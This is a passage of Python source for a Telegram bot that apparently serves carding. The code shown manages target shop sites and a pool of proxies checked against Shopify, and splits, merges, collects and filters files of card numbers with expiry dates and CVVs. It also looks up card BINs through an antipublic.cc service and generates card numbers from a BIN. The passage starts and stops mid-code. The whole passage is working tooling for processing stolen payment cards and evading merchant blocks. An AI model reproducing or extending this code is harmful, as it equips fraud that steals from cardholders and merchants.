        return
    try:
        site = message.text.split(' ', 1)[1].strip()
        if not site:
            tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/addsite https://example.com</code>"))
            return
        if not site.startswith('http'):
            site = f'https://{site}'
        current_sites = load_sites()
        if site in current_sites:
            tele_bot.reply_to(message, premium_emoji(f"⚠️ Site already exists: <code>{site}</code>"))
            return
        with open(SITES_FILE, 'a', encoding='utf-8') as f:
            f.write(f"{site}\n")
        tele_bot.reply_to(message, premium_emoji(f"✅ Site added: <code>{site}</code>"))
    except IndexError:
        tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/addsite https://example.com</code>"))

@tele_bot.message_handler(commands=['addproxy'])
@safe_handler
def add_proxy_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    try:
        args = message.text.split('\n')
        if len(args) < 2:
            tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/addproxy</code> followed by proxies, one per line."))
            return
        proxies_to_add = [line.strip() for line in args[1:] if line.strip()]
        if not proxies_to_add:
            tele_bot.reply_to(message, premium_emoji("❌ No proxies provided."))
            return
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Checking {len(proxies_to_add)} proxies..."))
        run_async(add_proxy_async(proxies_to_add, status_msg))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

async def add_proxy_async(proxies_to_add, status_msg):
    current_proxies = load_proxies()
    alive_proxies = []
    dead_proxies = []
    already_exists = []
    for i, proxy in enumerate(proxies_to_add, 1):
        if proxy in current_proxies:
            already_exists.append(proxy)
            continue
        safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"🔄 Checking [{i}/{len(proxies_to_add)}]: <code>{proxy[:30]}...</code>"))
        result = await test_proxy(proxy)
        if result['status'] == 'alive':
            alive_proxies.append(proxy)
            safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"✅ Alive: <code>{proxy[:30]}...</code>\n\n📊 Alive: {len(alive_proxies)} | Dead: {len(dead_proxies)}"))
        else:
            dead_proxies.append(proxy)
            safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Dead: <code>{proxy[:30]}...</code>\n\n📊 Alive: {len(alive_proxies)} | Dead: {len(dead_proxies)}"))
        await asyncio.sleep(2)
    if alive_proxies:
        with open(PROXY_FILE, 'a', encoding='utf-8') as f:
            for proxy in alive_proxies:
                f.write(f"{proxy}\n")
    result_text = f"""✅ Proxy Check & Add Complete!

📊 Results:
   ├ ✅ Alive (Added): {len(alive_proxies)}
   ├ ❌ Dead (Ignored): {len(dead_proxies)}
   ├ ⚠️ Existing (Skipped): {len(already_exists)}
   └ 📁 Total in proxy.txt: {len(load_proxies())}"""
    safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(result_text))

async def test_proxy(proxy):
    try:
        proxy_parts = proxy.split(':')
        if len(proxy_parts) == 4:
            ip, port, user, password = proxy_parts
            proxy_url = f'http://{user}:{password}@{ip}:{port}'
        elif len(proxy_parts) == 2:
            ip, port = proxy_parts
            proxy_url = f'http://{ip}:{port}'
        else:
            proxy_url = f'http://{proxy}'
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get('https://www.shopify.com', proxy=proxy_url) as res:
                if res.status == 200:
                    return {'proxy': proxy, 'status': 'alive'}
                else:
                    return {'proxy': proxy, 'status': 'dead'}
    except:
        return {'proxy': proxy, 'status': 'dead'}

@tele_bot.message_handler(commands=['proxy'])
@safe_handler
def proxy_command(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    proxies = load_proxies()
    if not proxies:
        tele_bot.reply_to(message, premium_emoji("❌ Proxy Not Found!"))
        return
    status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Checking {len(proxies)} proxies..."))
    run_async(proxy_check_async(proxies, status_msg))

async def proxy_check_async(proxies, status_msg):
    alive_proxies = []
    dead_proxies = []
    batch_size = 50
    total = len(proxies)
    for i in range(0, total, batch_size):
        batch = proxies[i:i + batch_size]
        tasks = [test_proxy(proxy) for proxy in batch]
        results = await asyncio.gather(*tasks)
        for res in results:
            if res['status'] == 'alive':
                alive_proxies.append(res['proxy'])
            else:
                dead_proxies.append(res['proxy'])
        safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"🔄 Checking proxies...\n\nChecked: {len(alive_proxies) + len(dead_proxies)}/{total}\nAlive: {len(alive_proxies)}\nDead: {len(dead_proxies)}"))
    with open(PROXY_FILE, 'w', encoding='utf-8') as f:
        for proxy in alive_proxies:
            f.write(f"{proxy}\n")
    safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"✅ Proxy Check Complete!\n\nTotal: {total}\nAlive: {len(alive_proxies)}\nRemoved: {len(dead_proxies)}"))

@tele_bot.message_handler(commands=['chkproxy'])
@safe_handler
def check_single_proxy(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    try:
        proxy = message.text.split(' ', 1)[1].strip()
        if not proxy:
            tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/chkproxy ip:port:user:pass</code>"))
            return
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Checking proxy: <code>{proxy}</code>..."))
        result = run_async(test_proxy(proxy))
        if result['status'] == 'alive':
            safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"✅ Proxy is ALIVE!\n\n<code>{proxy}</code>"))
        else:
            safe_edit(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Proxy is DEAD!\n\n<code>{proxy}</code>"))
    except:
        tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/chkproxy ip:port:user:pass</code>"))

@tele_bot.message_handler(commands=['rmproxy'])
@safe_handler
def remove_single_proxy(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    try:
        proxy_to_remove = message.text.split(' ', 1)[1].strip()
        if not proxy_to_remove:
            tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/rmproxy ip:port:user:pass</code>"))
            return
        current_proxies = load_proxies()
        if proxy_to_remove not in current_proxies:
            tele_bot.reply_to(message, premium_emoji(f"❌ Proxy not found: <code>{proxy_to_remove}</code>"))
            return
        new_proxies = [p for p in current_proxies if p != proxy_to_remove]
        with open(PROXY_FILE, 'w', encoding='utf-8') as f:
            for proxy in new_proxies:
                f.write(f"{proxy}\n")
        tele_bot.reply_to(message, premium_emoji(f"✅ Proxy removed!\n\n<code>{proxy_to_remove}</code>"))
    except:
        tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/rmproxy ip:port:user:pass</code>"))

@tele_bot.message_handler(commands=['rmproxyindex'])
@safe_handler
def remove_proxy_by_index(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    try:
        indices_str = message.text.split(' ', 1)[1].strip()
        if not indices_str:
            tele_bot.reply_to(message, premium_emoji("❌ Usage: <code>/rmproxyindex 1,2,3</code>"))
            return
        indices = [int(i.strip()) - 1 for i in indices_str.split(',')]
        current_proxies = load_proxies()
        if not current_proxies:
            tele_bot.reply_to(message, premium_emoji("❌ No proxies in proxy.txt"))
            return
        removed = []
        new_proxies = []
        for i, proxy in enumerate(current_proxies):
            if i in indices:
                removed.append(proxy)
            else:
                new_proxies.append(proxy)
        if not removed:
            tele_bot.reply_to(message, premium_emoji("❌ No valid indices found."))
            return
        with open(PROXY_FILE, 'w', encoding='utf-8') as f:
            for proxy in new_proxies:
                f.write(f"{proxy}\n")
        removed_text = "\n".join(removed[:10])
        tele_bot.reply_to(message, premium_emoji(f"✅ Removed {len(removed)} proxies!\n\nRemoved:\n<code>{removed_text}</code>"))
    except ValueError:
        tele_bot.reply_to(message, premium_emoji("❌ Invalid indices. Use numbers separated by commas."))

@tele_bot.message_handler(commands=['clearproxy'])
@safe_handler
def clear_all_proxies(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    current_proxies = load_proxies()
    count = len(current_proxies)
    if count == 0:
        tele_bot.reply_to(message, premium_emoji("❌ proxy.txt is already empty."))
        return
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    backup_filename = f"proxy_backup_{user_id}_{timestamp}.txt"
    with open(backup_filename, 'w', encoding='utf-8') as f:
        for proxy in current_proxies:
            f.write(f"{proxy}\n")
    with open(backup_filename, 'rb') as f:
        tele_bot.send_document(message.chat.id, f, caption=premium_emoji(f"📦 Backup of {count} proxies"))
    try:
        os.remove(backup_filename)
    except:
        pass
    with open(PROXY_FILE, 'w', encoding='utf-8') as f:
        f.write("")
    tele_bot.reply_to(message, premium_emoji(f"✅ Cleared all {count} proxies!"))

@tele_bot.message_handler(commands=['getproxy'])
@safe_handler
def get_all_proxies(message):
    user_id = message.from_user.id
    if user_id not in ADMIN_ID:
        return
    current_proxies = load_proxies()
    if not current_proxies:
        tele_bot.reply_to(message, premium_emoji("❌ No proxies in proxy.txt"))
        return
    if len(current_proxies) <= 50:
        proxy_list = "\n".join([f"{i+1}. <code>{p}</code>" for i, p in enumerate(current_proxies)])
        tele_bot.reply_to(message, premium_emoji(f"📋 All Proxies ({len(current_proxies)}):\n\n{proxy_list}"))
    else:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"proxies_{user_id}_{timestamp}.txt"
        with open(filename, 'w', encoding='utf-8') as f:
            for i, proxy in enumerate(current_proxies):
                f.write(f"{i+1}. {proxy}\n")
        with open(filename, 'rb') as f:
            tele_bot.send_document(message.chat.id, f, caption=premium_emoji(f"📋 All Proxies ({len(current_proxies)})"))
        try:
            os.remove(filename)
        except:
            pass

@tele_bot.message_handler(commands=['split'])
@safe_handler
def split_file(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    if not message.reply_to_message or not message.reply_to_message.document:
        tele_bot.reply_to(message, premium_emoji("❌ Please reply to a .txt file."))
        return
    if not message.reply_to_message.document.file_name.endswith('.txt'):
        tele_bot.reply_to(message, premium_emoji("❌ Please reply to a .txt file."))
        return
    run_async(load_split_file(message, user_id))

async def load_split_file(message, user_id):
    file_info = tele_bot.get_file(message.reply_to_message.document.file_id)
    file_path = f"temp_split_{int(time.time())}.txt"
    downloaded_file = tele_bot.download_file(file_info.file_path)
    with open(file_path, "wb") as f:
        f.write(downloaded_file)
    with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
        content = f.read()
    os.remove(file_path)
    cards = extract_cc(content)
    if not cards:
        tele_bot.reply_to(message, premium_emoji("❌ No valid cards found in file!"))
        return
    TEMP_FILE_DATA[user_id] = {'cards': cards, 'file_path': file_path}
    keyboard = types.InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        types.InlineKeyboardButton("📄 100", callback_data=f"split_size:100:{user_id}"),
        types.InlineKeyboardButton("📄 500", callback_data=f"split_size:500:{user_id}")
    )
    keyboard.add(
        types.InlineKeyboardButton("📄 1000", callback_data=f"split_size:1000:{user_id}"),
        types.InlineKeyboardButton("📄 5000", callback_data=f"split_size:5000:{user_id}")
    )
    keyboard.add(types.InlineKeyboardButton("✏️ Custom", callback_data=f"split_custom:{user_id}"))
    keyboard.add(types.InlineKeyboardButton("❌ Cancel", callback_data=f"split_cancel:{user_id}"))
    tele_bot.reply_to(message, premium_emoji(f"📁 File loaded: {len(cards)} cards found!\n\n📊 Select cards per file:"), reply_markup=keyboard)

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('split_size:'))
def split_size_callback(call):
    parts = call.data.split(':')
    chunk_size = int(parts[1])
    user_id = int(parts[2])
    if call.from_user.id != user_id:
        safe_answer_callback(call, "❌ Not your file!", True)
        return
    if user_id not in TEMP_FILE_DATA:
        safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji("❌ File not found!"))
        return
    run_async(process_split(call, chunk_size, user_id))

async def process_split(call, chunk_size, user_id):
    file_data = TEMP_FILE_DATA.pop(user_id)
    cards = file_data['cards']
    file_path = file_data['file_path']
    if os.path.exists(file_path):
        try:
            os.remove(file_path)
        except:
            pass
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(f"🔄 Splitting {len(cards)} cards..."))
    chunks = [cards[i:i + chunk_size] for i in range(0, len(cards), chunk_size)]
    for i, chunk in enumerate(chunks, 1):
        filename = f"cards_part_{i}_of_{len(chunks)}.txt"
        with open(filename, 'w', encoding='utf-8') as f:
            for card in chunk:
                f.write(f"{card}\n")
        with open(filename, 'rb') as f:
            tele_bot.send_document(user_id, f, caption=premium_emoji(f"📄 Part {i}/{len(chunks)}\n🔢 Cards: {len(chunk)}"))
        try:
            os.remove(filename)
        except:
            pass
        await asyncio.sleep(2)
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji(f"✅ Split complete!\n\n📊 Total: {len(cards)} cards\n📁 Files: {len(chunks)}"))

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('split_custom:'))
def split_custom_callback(call):
    user_id = int(call.data.split(':')[1])
    if call.from_user.id != user_id:
        safe_answer_callback(call, "❌ Not your file!", True)
        return
    if user_id not in TEMP_FILE_DATA:
        safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji("❌ File not found!"))
        return
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji("📝 Send the number of cards per file (10-15000):"))
    tele_bot.register_next_step_handler(call.message, process_custom_split, user_id)

def process_custom_split(message, user_id):
    try:
        chunk_size = int(message.text.strip())
        if chunk_size < 10 or chunk_size > 15000:
            tele_bot.reply_to(message, premium_emoji("❌ Please enter a number between 10 and 15000."))
            return
        if user_id not in TEMP_FILE_DATA:
            tele_bot.reply_to(message, premium_emoji("❌ File not found! Please use /split again."))
            return
        file_data = TEMP_FILE_DATA.pop(user_id)
        cards = file_data['cards']
        file_path = file_data.get('file_path', '')
        if os.path.exists(file_path):
            try:
                os.remove(file_path)
            except:
                pass
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Splitting {len(cards)} cards..."))
        run_async(process_split_async(message, status_msg, user_id, cards, chunk_size))
    except ValueError:
        tele_bot.reply_to(message, premium_emoji("❌ Please enter a valid number."))

async def process_split_async(message, status_msg, user_id, cards, chunk_size):
    chunks = [cards[i:i + chunk_size] for i in range(0, len(cards), chunk_size)]
    for i, chunk in enumerate(chunks, 1):
        filename = f"cards_part_{i}_of_{len(chunks)}.txt"
        with open(filename, 'w', encoding='utf-8') as f:
            for card in chunk:
                f.write(f"{card}\n")
        with open(filename, 'rb') as f:
            tele_bot.send_document(user_id, f, caption=premium_emoji(f"📄 Part {i}/{len(chunks)}\n🔢 Cards: {len(chunk)}"))
        try:
            os.remove(filename)
        except:
            pass
        await asyncio.sleep(2)
    safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"✅ Split complete!\n\n📊 Total: {len(cards)} cards\n📁 Files: {len(chunks)}"))

@tele_bot.callback_query_handler(func=lambda call: call.data.startswith('split_cancel:'))
def split_cancel_callback(call):
    user_id = int(call.data.split(':')[1])
    if call.from_user.id != user_id:
        safe_answer_callback(call, "❌ Not your file!", True)
        return
    if user_id in TEMP_FILE_DATA:
        file_data = TEMP_FILE_DATA.pop(user_id)
        if os.path.exists(file_data['file_path']):
            try:
                os.remove(file_data['file_path'])
            except:
                pass
    safe_edit_or_send(call.message.chat.id, call.message.message_id, premium_emoji("❌ Cancelled."))
    safe_answer_callback(call, "✅ Cancelled", True)

@tele_bot.message_handler(commands=['merge'])
@safe_handler
def merge_files(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    if user_id in MERGE_DATA:
        tele_bot.reply_to(message, premium_emoji("⚠️ You already have an active merge!"))
        return
    MERGE_DATA[user_id] = {
        'cards': [],
        'files': 0,
        'start_time': datetime.now(),
        'expire_time': datetime.now() + timedelta(minutes=10)
    }
    keyboard = types.ReplyKeyboardMarkup(row_width=3, resize_keyboard=True)
    keyboard.add("📂 MERGE", "⏰ +5M", "❌ CANCEL")
    tele_bot.reply_to(message, premium_emoji(f"📂 Merge Mode Activated!\n\n⏱️ Time Left: 10 minutes\n📁 Files: 0\n💳 Cards: 0\n\nSend me .txt files and press MERGE to finish."), reply_markup=keyboard)
    threading.Timer(600, merge_auto_cancel, args=[user_id]).start()

def merge_auto_cancel(user_id):
    if user_id in MERGE_DATA:
        MERGE_DATA.pop(user_id, None)
        try:
            tele_bot.send_message(user_id, premium_emoji("⏰ Merge expired after 10 minutes!"))
        except:
            pass

@tele_bot.message_handler(func=lambda m: m.text == "📂 MERGE")
def merge_button(message):
    user_id = message.from_user.id
    if user_id not in MERGE_DATA:
        tele_bot.reply_to(message, premium_emoji("❌ No active merge!"))
        return
    data = MERGE_DATA.pop(user_id)
    cards = data['cards']
    if not cards:
        tele_bot.reply_to(message, premium_emoji("❌ No cards collected!"))
        return
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"merged_cards_{timestamp}.txt"
    with open(filename, 'w', encoding='utf-8') as f:
        for card in cards:
            f.write(f"{card}\n")
    with open(filename, 'rb') as f:
        tele_bot.send_document(user_id, f, caption=premium_emoji(f"📂 Merge Complete!\n\n📁 Files Merged: {data['files']}\n💳 Total Cards: {len(cards)}"))
    try:
        os.remove(filename)
    except:
        pass
    keyboard = types.ReplyKeyboardRemove()
    tele_bot.send_message(user_id, premium_emoji(f"✅ Merged {len(cards)} cards from {data['files']} files!"), reply_markup=keyboard)

@tele_bot.message_handler(func=lambda m: m.text == "⏰ +5M")
def extend_merge(message):
    user_id = message.from_user.id
    if user_id not in MERGE_DATA:
        tele_bot.reply_to(message, premium_emoji("❌ No active merge!"))
        return
    data = MERGE_DATA[user_id]
    data['expire_time'] = data['expire_time'] + timedelta(minutes=5)
    remaining = int((data['expire_time'] - datetime.now()).total_seconds() / 60)
    tele_bot.reply_to(message, premium_emoji(f"⏱️ +5 minutes added!\n📊 Remaining: {remaining} minutes"))

@tele_bot.message_handler(func=lambda m: m.text == "❌ CANCEL")
def cancel_merge(message):
    user_id = message.from_user.id
    if user_id not in MERGE_DATA:
        tele_bot.reply_to(message, premium_emoji("❌ No active merge!"))
        return
    MERGE_DATA.pop(user_id, None)
    keyboard = types.ReplyKeyboardRemove()
    tele_bot.reply_to(message, premium_emoji("❌ Merge Cancelled!"), reply_markup=keyboard)

@tele_bot.message_handler(func=lambda m: m.text and m.reply_to_message and m.reply_to_message.document and m.reply_to_message.document.file_name.endswith('.txt'))
def merge_handler(message):
    user_id = message.from_user.id
    if user_id not in MERGE_DATA:
        return
    if message.text in ["📂 MERGE", "⏰ +5M", "❌ CANCEL"]:
        return
    run_async(process_merge_file(message, user_id))

async def process_merge_file(message, user_id):
    file_info = tele_bot.get_file(message.reply_to_message.document.file_id)
    file_path = f"temp_merge_{int(time.time())}.txt"
    downloaded_file = tele_bot.download_file(file_info.file_path)
    with open(file_path, "wb") as f:
        f.write(downloaded_file)
    with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
        content = f.read()
    os.remove(file_path)
    cards = extract_cc(content)
    if cards:
        data = MERGE_DATA[user_id]
        data['cards'].extend(cards)
        data['files'] += 1

@tele_bot.message_handler(commands=['collect'])
@safe_handler
def collect_cards(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    if user_id in COLLECT_DATA:
        tele_bot.reply_to(message, premium_emoji("⚠️ You already have an active collection!"))
        return
    COLLECT_DATA[user_id] = {
        'cards': [],
        'start_time': datetime.now(),
        'expire_time': datetime.now() + timedelta(minutes=10)
    }
    keyboard = types.ReplyKeyboardMarkup(row_width=3, resize_keyboard=True)
    keyboard.add("📥 COLLECT", "⏰ +5 MIN", "❌ CANCEL")
    tele_bot.reply_to(message, premium_emoji(f"📥 Collection Mode Activated!\n\n⏱️ Time Left: 10 minutes\n💳 Cards: 0\n\nSend me cards and press COLLECT to finish."), reply_markup=keyboard)
    threading.Timer(600, collect_auto_cancel, args=[user_id]).start()

def collect_auto_cancel(user_id):
    if user_id in COLLECT_DATA:
        COLLECT_DATA.pop(user_id, None)
        try:
            tele_bot.send_message(user_id, premium_emoji("⏰ Collection expired after 10 minutes!"))
        except:
            pass

@tele_bot.message_handler(func=lambda m: m.text == "📥 COLLECT")
def collect_button(message):
    user_id = message.from_user.id
    if user_id not in COLLECT_DATA:
        tele_bot.reply_to(message, premium_emoji("❌ No active collection!"))
        return
    data = COLLECT_DATA.pop(user_id)
    cards = data['cards']
    if not cards:
        tele_bot.reply_to(message, premium_emoji("❌ No cards collected!"))
        return
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"collected_cards_{timestamp}.txt"
    with open(filename, 'w', encoding='utf-8') as f:
        for card in cards:
            f.write(f"{card}\n")
    with open(filename, 'rb') as f:
        tele_bot.send_document(user_id, f, caption=premium_emoji(f"📥 Collection Complete!\n💳 Total Cards: {len(cards)}"))
    try:
        os.remove(filename)
    except:
        pass
    keyboard = types.ReplyKeyboardRemove()
    tele_bot.send_message(user_id, premium_emoji(f"✅ Collected {len(cards)} cards!"), reply_markup=keyboard)

@tele_bot.message_handler(func=lambda m: m.text == "⏰ +5 MIN")
def extend_collect(message):
    user_id = message.from_user.id
    if user_id not in COLLECT_DATA:
        tele_bot.reply_to(message, premium_emoji("❌ No active collection!"))
        return
    data = COLLECT_DATA[user_id]
    data['expire_time'] = data['expire_time'] + timedelta(minutes=5)
    remaining = int((data['expire_time'] - datetime.now()).total_seconds() / 60)
    tele_bot.reply_to(message, premium_emoji(f"⏱️ +5 minutes added!\n📊 Remaining: {remaining} minutes"))

@tele_bot.message_handler(func=lambda m: m.text == "❌ CANCEL")
def cancel_collect(message):
    user_id = message.from_user.id
    if user_id not in COLLECT_DATA:
        tele_bot.reply_to(message, premium_emoji("❌ No active collection!"))
        return
    COLLECT_DATA.pop(user_id, None)
    keyboard = types.ReplyKeyboardRemove()
    tele_bot.reply_to(message, premium_emoji("❌ Collection Cancelled!"), reply_markup=keyboard)

@tele_bot.message_handler(func=lambda m: m.text and not m.text.startswith('/') and not m.text in ["📥 COLLECT", "⏰ +5 MIN", "❌ CANCEL"])
def collect_cards_handler(message):
    user_id = message.from_user.id
    if user_id not in COLLECT_DATA:
        return
    cards = extract_cc(message.text)
    if cards:
        data = COLLECT_DATA[user_id]
        data['cards'].extend(cards)

@tele_bot.message_handler(commands=['clean'])
@safe_handler
def clean_file(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    if not message.reply_to_message or not message.reply_to_message.document:
        tele_bot.reply_to(message, premium_emoji("❌ Please reply to a .txt file."))
        return
    if not message.reply_to_message.document.file_name.endswith('.txt'):
        tele_bot.reply_to(message, premium_emoji("❌ Please reply to a .txt file."))
        return
    status_msg = tele_bot.reply_to(message, premium_emoji("🔄 Processing file..."))
    run_async(clean_file_async(message, status_msg, user_id))

async def clean_file_async(message, status_msg, user_id):
    try:
        file_info = tele_bot.get_file(message.reply_to_message.document.file_id)
        file_path = f"temp_clean_{int(time.time())}.txt"
        downloaded_file = tele_bot.download_file(file_info.file_path)
        with open(file_path, "wb") as f:
            f.write(downloaded_file)
        with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
        os.remove(file_path)
        cards = extract_cc(content)
        if not cards:
            safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji("❌ No cards found in file!"))
            return
        valid_cards = []
        expired_cards = []
        invalid_lines = []
        current_year = datetime.now().year
        current_month = datetime.now().month
        for card in cards:
            parts = card.split("|")
            if len(parts) == 4:
                cc, mm, yy, cvv = parts
                try:
                    card_year = int(yy)
                    card_month = int(mm)
                    if card_year > current_year or (card_year == current_year and card_month >= current_month):
                        valid_cards.append(card)
                    else:
                        expired_cards.append(card)
                except Exception:
                    valid_cards.append(card)
            else:
                invalid_lines.append(card)
        if not valid_cards and not expired_cards and not invalid_lines:
            safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji("❌ No cards found in file!"))
            return
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        clean_filename = f"cleaned_cards_{timestamp}.txt"
        with open(clean_filename, "w", encoding='utf-8') as f:
            for card in valid_cards:
                f.write(f"{card}\n")
        with open(clean_filename, 'rb') as f:
            tele_bot.send_document(user_id, f, caption=premium_emoji(f"🧹 Cleaned File\n\n✅ Valid: {len(valid_cards)}"))
        try:
            os.remove(clean_filename)
        except:
            pass
        if expired_cards:
            expired_filename = f"expired_cards_{timestamp}.txt"
            with open(expired_filename, "w", encoding='utf-8') as f:
                for card in expired_cards:
                    f.write(f"{card}\n")
            with open(expired_filename, 'rb') as f:
                tele_bot.send_document(user_id, f, caption=premium_emoji(f"⏱️ Expired: {len(expired_cards)}"))
            try:
                os.remove(expired_filename)
            except:
                pass
        if invalid_lines:
            invalid_filename = f"invalid_lines_{timestamp}.txt"
            with open(invalid_filename, "w", encoding='utf-8') as f:
                for line in invalid_lines:
                    f.write(f"{line}\n")
            with open(invalid_filename, 'rb') as f:
                tele_bot.send_document(user_id, f, caption=premium_emoji(f"❌ Invalid: {len(invalid_lines)}"))
            try:
                os.remove(invalid_filename)
            except:
                pass
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"✅ Cleaning Done!\n\n📊 Summary:\n├ ✅ Valid: {len(valid_cards)}\n├ ⏱️ Expired: {len(expired_cards)}\n└ ❌ Invalid: {len(invalid_lines)}"))
    except Exception as e:
        log_error(e, "clean_file_async")
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['bin'])
@safe_handler
def bin_lookup(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    try:
        bin_number = message.text.split()[1].strip()[:6]
        if not bin_number.isdigit() or len(bin_number) < 6:
            tele_bot.reply_to(message, premium_emoji("❌ Invalid BIN! Enter at least 6 digits."))
            return
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Looking up BIN <code>{bin_number}</code>..."))
        run_async(bin_lookup_async(bin_number, status_msg))
    except:
        tele_bot.reply_to(message, premium_emoji("📝 Usage: <code>/bin 411111</code>"))

async def bin_lookup_async(bin_number, status_msg):
    try:
        timeout = aiohttp.ClientTimeout(total=10)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f'https://bins.antipublic.cc/bins/{bin_number}') as res:
                if res.status != 200:
                    safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ BIN <code>{bin_number}</code> Not Found!"))
                    return
                data = await res.json()
                brand = data.get('brand', '-')
                bin_type = data.get('type', '-')
                level = data.get('level', '-')
                bank = data.get('bank', '-')
                country = data.get('country_name', '-')
                flag = data.get('country_flag', '')
                prepaid = data.get('prepaid', False)
                card_type = data.get('card_type', '-')
                prepaid_text = "✅ Prepaid" if prepaid else "❌ Not Prepaid"
                result = f"""🔍 <b>BIN Lookup</b>

💡  BIN: <code>{bin_number}</code>
💡  Brand: {brand}
📝  Type: {bin_type}
💳  Card Type: {card_type}
⭐  Level: {level}
🏦  Bank: {bank}
💡  Country: {country} {flag}
💵  Prepaid: {prepaid_text}
💡 Made By @im_porto"""
                safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(result))
    except Exception as e:
        safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji(f"❌ Error: {e}"))

@tele_bot.message_handler(commands=['gen'])
@safe_handler
def gen_cards(message):
    user_id = message.from_user.id
    if not is_premium(user_id):
        tele_bot.reply_to(message, premium_emoji("❌ Access Denied\n\nOnly premium users can use this."))
        return
    try:
        parts = message.text.split()
        if len(parts) < 2:
            tele_bot.reply_to(message, premium_emoji("""📝 Usage: <code>/gen BIN [count]</code>
Examples:
<code>/gen 415920</code>
<code>/gen 415920 20</code>
<code>/gen 415920|12|2028|123 10</code>"""))
            return
        args = parts[1]
        count = 10
        if len(parts) > 2:
            try:
                count = int(parts[2])
                if count > 5000:
                    count = 5000
            except:
                pass
        status_msg = tele_bot.reply_to(message, premium_emoji(f"🔄 Generating {count} cards..."))
        run_async(gen_cards_async(args, count, status_msg, user_id))
    except Exception as e:
        tele_bot.reply_to(message, premium_emoji(f"❌ Error: {e}"))

async def gen_cards_async(args, count, status_msg, user_id):
    try:
        if '|' in args:
            bin_parts = args.split('|')
            prefix = bin_parts[0][:6]
            mm = bin_parts[1] if len(bin_parts) > 1 else 'xx'
            yy = bin_parts[2] if len(bin_parts) > 2 else 'xx'
            cvv = bin_parts[3] if len(bin_parts) > 3 else 'xxx'
        else:
            prefix = args[:6]
            mm = 'xx'
            yy = 'xx'
            cvv = 'xxx'
        if not prefix.isdigit() or len(prefix) < 6:
            safe_edit_or_send(status_msg.chat.id, status_msg.message_id, premium_emoji("❌ Invalid BIN! Must be at least 6 digits."))
            return
        cards = []
        current_yy = datetime.now().year % 100
        for _ in range(count):
            card = prefix
            if len(card) < 16:
                card += ''.join(random.choices('0123456789', k=16 - len(card)))
            mm_final = mm if mm != 'xx' else f"{random.randint(1, 12):02d}"
            yy_final = yy if yy != 'xx' else f"{random.randint(current_yy, current_yy + 5)}"
            cvv_final = cvv if cvv != 'xxx' else f"{random.randint(100, 999)}"
            cards.append(f"{card}|{mm_final}|{yy_final}|{cvv_final}")
        bin_info = await get_bin_info(prefix)
        brand, bin_type, level, bank, country, flag = bin_info
        is_amex = prefix.startswith("34") or prefix.startswith("37")
